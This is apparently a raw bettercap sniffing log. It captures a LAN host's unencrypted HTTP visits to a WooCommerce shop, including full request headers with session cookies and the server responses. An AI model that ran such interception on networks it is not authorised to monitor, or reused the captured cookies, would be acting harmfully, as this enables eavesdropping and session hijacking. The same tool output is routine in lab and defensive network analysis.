192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/images/sprites.png
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/images/sprites.png
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.4 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.1 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (2.6 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (2.6 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.1 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.1 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.https] sni MELIH > https://l.sharethis.com
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.https] sni MELIH > https://l.sharethis.com
[13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/images/empty-cart@2x.png
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/images/empty-cart@2x.png
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/js/jquery.customSelect.min.js?ver=0.3.0
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/js/jquery.customSelect.min.js?ver=0.3.0
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (4.1 kB font/woff2)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.2 kB font/woff2)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (19 kB image/png)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.2 kB image/png)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (26 kB image/png)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.2 kB image/png)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/js/owl.carousel.min.js?ver=v1.3.3
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/js/owl.carousel.min.js?ver=v1.3.3
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (4.2 kB image/png)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.2 kB image/png)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.8 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.8 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/plugins/woocommerce/assets/js/select2/select2.full.min.js?ver=4.0.3
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/plugins/woocommerce/assets/js/select2/select2.full.min.js?ver=4.0.3
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/js/jquery.fitvids.js?ver=1.0.3
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/js/jquery.fitvids.js?ver=1.0.3
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/js/fresco.js?ver=1.4.11
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/js/fresco.js?ver=1.4.11
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/js/jquery.mixitup.min.js?ver=2.1.1
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/js/jquery.mixitup.min.js?ver=2.1.1
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (24 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.1 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/js/jquery.stellar.min.js?ver=0.6.2
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/js/jquery.stellar.min.js?ver=0.6.2
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (75 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.1 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/js/swiper.jquery.min.js?ver=3.3.1
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/js/swiper.jquery.min.js?ver=3.3.1
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (2.8 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.1 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/js/init.js
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/js/init.js
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (2.6 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.1 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (13 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.1 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-includes/js/wp-embed.min.js?ver=5.0.18
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-includes/js/wp-embed.min.js?ver=5.0.18
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (13 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.1 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/admin/assets/images/payment_cards.png
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/themes/theretailer/admin/assets/images/payment_cards.png
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (9.8 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.1 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-includes/js/wp-emoji-release.min.js?ver=5.0.18
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-includes/js/wp-emoji-release.min.js?ver=5.0.18
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (19 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.1 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/plugins/woocommerce/assets/css/woocommerce-smallscreen.css?ver=3.5.2
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/plugins/woocommerce/assets/css/woocommerce-smallscreen.css?ver=3.5.2
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.4 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.4 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.2 kB image/png)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.2 kB image/png)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.0 kB text/html; charset=UTF-8)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.0 kB text/html; charset=UTF-8)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (12 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.1 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (6.8 kB text/css)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (6.8 kB text/css)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH POST unicornitems.com/?ga_action=googleanalytics_get_script
192.168.1.0/24 > 192.168.1.11  »  
POST /?ga_action=googleanalytics_get_script HTTP/1.1
Host: unicornitems.com
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36 Edg/106.0.1370.47
Origin: http://unicornitems.com
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
Content-Length: 33
X-Requested-With: XMLHttpRequest
Referer: http://unicornitems.com/
Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; fpestid=vd1FLhXuibtktWsaaZf16sA-i_iSrKX8U_-uWp-OImf2PG2EMxyMpxS3lFFYvKZqpI3WDw
Connection: keep-alive
Accept: */*
Content-Type: application/x-www-form-urlencoded; charset=UTF-8

action=googleanalytics_get_script

192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH POST unicornitems.com/?ga_action=googleanalytics_get_script

POST /?ga_action=googleanalytics_get_script HTTP/1.1
Host: unicornitems.com
Content-Length: 33
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36 Edg/106.0.1370.47
Origin: http://unicornitems.com
Referer: http://unicornitems.com/
Accept-Language: en-US,en;q=0.9
Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; fpestid=vd1FLhXuibtktWsaaZf16sA-i_iSrKX8U_-uWp-OImf2PG2EMxyMpxS3lFFYvKZqpI3WDw
Connection: keep-alive
Accept: */*
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Accept-Encoding: gzip, deflate

action=googleanalytics_get_script

192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH POST unicornitems.com/?wc-ajax=get_refreshed_fragments

POST /?wc-ajax=get_refreshed_fragments HTTP/1.1
Host: unicornitems.com
Referer: http://unicornitems.com/
Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; fpestid=vd1FLhXuibtktWsaaZf16sA-i_iSrKX8U_-uWp-OImf2PG2EMxyMpxS3lFFYvKZqpI3WDw
Content-Length: 0
Accept: */*
Origin: http://unicornitems.com
X-Requested-With: XMLHttpRequest
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36 Edg/106.0.1370.47



192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH POST unicornitems.com/wp-admin/admin-ajax.php

POST /wp-admin/admin-ajax.php HTTP/1.1
Host: unicornitems.com
Content-Length: 31
Accept: */*
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Referer: http://unicornitems.com/
Accept-Language: en-US,en;q=0.9
Connection: keep-alive
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36 Edg/106.0.1370.47
Origin: http://unicornitems.com
Accept-Encoding: gzip, deflate
Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; fpestid=vd1FLhXuibtktWsaaZf16sA-i_iSrKX8U_-uWp-OImf2PG2EMxyMpxS3lFFYvKZqpI3WDw

action=refresh_dynamic_contents

192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH POST unicornitems.com/?wc-ajax=get_refreshed_fragments

POST /?wc-ajax=get_refreshed_fragments HTTP/1.1
Host: unicornitems.com
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36 Edg/106.0.1370.47
Origin: http://unicornitems.com
Referer: http://unicornitems.com/
Accept-Encoding: gzip, deflate
Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; fpestid=vd1FLhXuibtktWsaaZf16sA-i_iSrKX8U_-uWp-OImf2PG2EMxyMpxS3lFFYvKZqpI3WDw
Content-Length: 0
X-Requested-With: XMLHttpRequest
Accept-Language: en-US,en;q=0.9
Connection: keep-alive
Accept: */*



192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-includes/js/thickbox/loadingAnimation.gif
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH POST unicornitems.com/wp-admin/admin-ajax.php

POST /wp-admin/admin-ajax.php HTTP/1.1
Host: unicornitems.com
Content-Length: 31
Accept: */*
User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36 Edg/106.0.1370.47
Referer: http://unicornitems.com/
Connection: keep-alive
Origin: http://unicornitems.com
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; fpestid=vd1FLhXuibtktWsaaZf16sA-i_iSrKX8U_-uWp-OImf2PG2EMxyMpxS3lFFYvKZqpI3WDw
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded; charset=UTF-8

action=refresh_dynamic_contents

192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-includes/js/thickbox/loadingAnimation.gif
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (15 kB image/gif)
192.168.1.0/24 > 192.168.1.11  » [13:38:29] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.2 kB image/gif)
192.168.1.0/24 > 192.168.1.11  » [13:38:30] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/uploads/2017/01/favicon.png
192.168.1.0/24 > 192.168.1.11  » [13:38:30] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/uploads/2017/01/favicon.png
[13:38:30] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.2 kB image/png)
192.168.1.0/24 > 192.168.1.11  » [13:38:30] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.2 kB image/png)
192.168.1.0/24 > 192.168.1.11  » [13:38:30] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (210 B application/json; charset=UTF-8)
192.168.1.0/24 > 192.168.1.11  »  
HTTP/1.1 200 OK
Connection: Keep-Alive
Date: Sat, 29 Oct 2022 17:38:29 GMT
X-Robots-Tag: noindex
X-Powered-By: PHP/7.3.33
Content-Type: application/json; charset=UTF-8
Cache-Control: no-cache, must-revalidate, max-age=0
Vary: Accept-Encoding
Server: Apache
Pragma: no-cache
X-Content-Type-Options: nosniff
Expires: Wed, 11 Jan 1984 05:00:00 GMT
Keep-Alive: timeout=5
Access-Control-Allow-Origin: http://unicornitems.com
Access-Control-Allow-Credentials: true

{
  "fragments": {
    "div.widget_shopping_cart_content": "<div class=\"widget_shopping_cart_content\">\n\n\t<p class=\"woocommerce-mini-cart__empty-message\">No products in the cart.<\/p>\n\n\n<\/div>"
  },
  "cart_hash": ""
}

192.168.1.0/24 > 192.168.1.11  » [13:38:30] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:38:30] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (210 B application/json; charset=UTF-8)

HTTP/1.1 200 OK
Date: Sat, 29 Oct 2022 17:38:29 GMT
X-Powered-By: PHP/7.3.33
Access-Control-Allow-Origin: http://unicornitems.com
Access-Control-Allow-Credentials: true
Content-Type: application/json; charset=UTF-8
Pragma: no-cache
X-Content-Type-Options: nosniff
Expires: Wed, 11 Jan 1984 05:00:00 GMT
Cache-Control: no-cache, must-revalidate, max-age=0
Vary: Accept-Encoding
Server: Apache
X-Robots-Tag: noindex
Keep-Alive: timeout=5
Connection: Keep-Alive

{
  "fragments": {
    "div.widget_shopping_cart_content": "<div class=\"widget_shopping_cart_content\">\n\n\t<p class=\"woocommerce-mini-cart__empty-message\">No products in the cart.<\/p>\n\n\n<\/div>"
  },
  "cart_hash": ""
}

192.168.1.0/24 > 192.168.1.11  » [13:38:30] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (493 B text/html; charset=UTF-8)
192.168.1.0/24 > 192.168.1.11  » [13:38:30] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (493 B text/html; charset=UTF-8)
192.168.1.0/24 > 192.168.1.11  » [13:38:30] [net.sniff.https] sni MELIH > https://google-analytics.com
192.168.1.0/24 > 192.168.1.11  » [13:38:30] [net.sniff.https] sni MELIH > https://google-analytics.com
192.168.1.0/24 > 192.168.1.11  » [13:38:30] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (206 B application/json; charset=UTF-8)

HTTP/1.1 200 OK
Vary: Accept-Encoding
X-Powered-By: PHP/7.3.33
Pragma: no-cache
Access-Control-Allow-Credentials: true
Server: Apache
Access-Control-Allow-Origin: http://unicornitems.com
Date: Sat, 29 Oct 2022 17:38:29 GMT
X-Frame-Options: SAMEORIGIN
Expires: Wed, 11 Jan 1984 05:00:00 GMT
Cache-Control: no-cache, must-revalidate, max-age=0
Referrer-Policy: strict-origin-when-cross-origin
Keep-Alive: timeout=5
Connection: Keep-Alive
Content-Type: application/json; charset=UTF-8
X-Robots-Tag: noindex
X-Content-Type-Options: nosniff

{
  "cart_count_products": 0,
  "cart_total": "<span class=\"woocommerce-Price-amount amount\"><span class=\"woocommerce-Price-currencySymbol\">&#36;<\/span>0.00<\/span>",
  "cart_count_products_with_label": "0 items"
}

192.168.1.0/24 > 192.168.1.11  » [13:38:30] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (206 B application/json; charset=UTF-8)

HTTP/1.1 200 OK
X-Robots-Tag: noindex
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
Content-Type: application/json; charset=UTF-8
Date: Sat, 29 Oct 2022 17:38:29 GMT
Server: Apache
X-Powered-By: PHP/7.3.33
Access-Control-Allow-Credentials: true
Connection: Keep-Alive
Pragma: no-cache
Access-Control-Allow-Origin: http://unicornitems.com
Cache-Control: no-cache, must-revalidate, max-age=0
X-Frame-Options: SAMEORIGIN
Expires: Wed, 11 Jan 1984 05:00:00 GMT
Vary: Accept-Encoding
Keep-Alive: timeout=5

{
  "cart_count_products": 0,
  "cart_total": "<span class=\"woocommerce-Price-amount amount\"><span class=\"woocommerce-Price-currencySymbol\">&#36;<\/span>0.00<\/span>",
  "cart_count_products_with_label": "0 items"
}

192.168.1.0/24 > 192.168.1.11  » [13:38:31] [net.sniff.https] sni MELIH > https://a.nel.cloudflare.com
192.168.1.0/24 > 192.168.1.11  » [13:38:31] [net.sniff.https] sni MELIH > https://a.nel.cloudflare.com
192.168.1.0/24 > 192.168.1.11  » [13:38:31] [net.sniff.http.request] http MELIH GET ctldl.windowsupdate.com/msdownload/update/v3/static/trustedr/en/authrootstl.cab?507e1a35ed984c10
192.168.1.0/24 > 192.168.1.11  » [13:38:31] [net.sniff.http.request] http MELIH GET ctldl.windowsupdate.com/msdownload/update/v3/static/trustedr/en/authrootstl.cab?507e1a35ed984c10
192.168.1.0/24 > 192.168.1.11  » [13:38:31] [net.sniff.http.response] http 93.184.221.240:80 200 OK -> MELIH (2.6 kB application/vnd.ms-cab-compressed)
192.168.1.0/24 > 192.168.1.11  » [13:38:31] [net.sniff.http.response] http 93.184.221.240:80 200 OK -> MELIH (1.1 kB application/vnd.ms-cab-compressed)
192.168.1.0/24 > 192.168.1.11  » [13:38:34] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:38:35] [net.sniff.mdns] mdns 192 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:35] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:38:35] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:38:39] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:39] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
[13:38:40] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:40] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:43] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:43] [net.sniff.https] sni MELIH > https://nav-edge.smartscreen.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:38:43] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:43] [net.sniff.https] sni MELIH > https://nav-edge.smartscreen.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:38:43] [net.sniff.http.request] http MELIH GET unicornitems.com/my-account/
192.168.1.0/24 > 192.168.1.11  » [13:38:43] [net.sniff.http.request] http MELIH GET unicornitems.com/my-account/
192.168.1.0/24 > 192.168.1.11  » [13:38:43] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (78 kB text/html; charset=UTF-8)
192.168.1.0/24 > 192.168.1.11  » [13:38:43] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (916 B text/html; charset=UTF-8)
192.168.1.0/24 > 192.168.1.11  » [13:38:43] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-includes/js/zxcvbn-async.min.js?ver=1.0
192.168.1.0/24 > 192.168.1.11  » [13:38:43] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-includes/js/zxcvbn-async.min.js?ver=1.0
192.168.1.0/24 > 192.168.1.11  » [13:38:43] [net.sniff.https] sni MELIH > https://services.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:38:43] [net.sniff.https] sni MELIH > https://services.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:38:43] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/plugins/woocommerce/assets/js/selectWoo/selectWoo.full.min.js?ver...
192.168.1.0/24 > 192.168.1.11  » [13:38:43] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/plugins/woocommerce/assets/js/selectWoo/selectWoo.full.min.js?ver...
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-includes/js/zxcvbn-async.min.js?ver=1.0
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-includes/js/zxcvbn-async.min.js?ver=1.0
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (316 B application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (316 B application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (77 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (1.1 kB application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.https] sni MELIH > https://services.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.https] sni MELIH > https://services.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-admin/js/password-strength-meter.min.js?ver=5.0.18
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.https] sni MELIH > https://services.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.https] sni MELIH > https://services.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-admin/js/password-strength-meter.min.js?ver=5.0.18
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/plugins/woocommerce/assets/js/frontend/password-strength-meter.mi...
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.request] http MELIH GET unicornitems.com/wp-content/plugins/woocommerce/assets/js/frontend/password-strength-meter.mi...
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.https] sni MELIH > https://services.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.https] sni MELIH > https://services.bingapis.com
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (316 B application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (316 B application/javascript)
192.168.1.0/24 > 192.168.1.11  » [13:38:44] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (745 B application/javascript)
